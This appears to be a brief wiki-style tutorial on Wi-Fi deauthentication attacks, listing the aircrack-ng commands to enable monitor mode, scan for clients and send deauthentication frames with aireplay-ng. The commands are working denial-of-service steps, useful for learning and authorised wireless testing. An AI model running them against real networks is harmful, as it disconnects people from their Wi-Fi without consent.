[home](home)
# Wi-Fi deauthentication attack

A Wi-Fi deauthentication attack is a type of denial-of-service attack that targets communication between a user and a Wi-Fi wireless access point.

The IEEE 802.11 (Wi-Fi) protocol contains the provision for a deauthentication frame.

[Deauthentication attack with aircrack-ng](http://www.aircrack-ng.org/doku.php?id=deauthentication)

Kill interfering processes:
`airmon-ng check kill`

Put interface in monitor mode:
`airmon-ng start wlan0`

List stations and connected clients:
`airodump-ng wlan0mon`

Put the interface on a specific channel:
`airodump-ng -c 6 wlan0mon`

Deauthenticate client from station:
`aireplay-ng -0 1 -a 11:22:33:44:55:66 -c 11:22:33:44:55:66 wlan0mon`

* -0 ... deauthenticate
* 1  ... number of deauthentications
* -a ... station
* -c ... client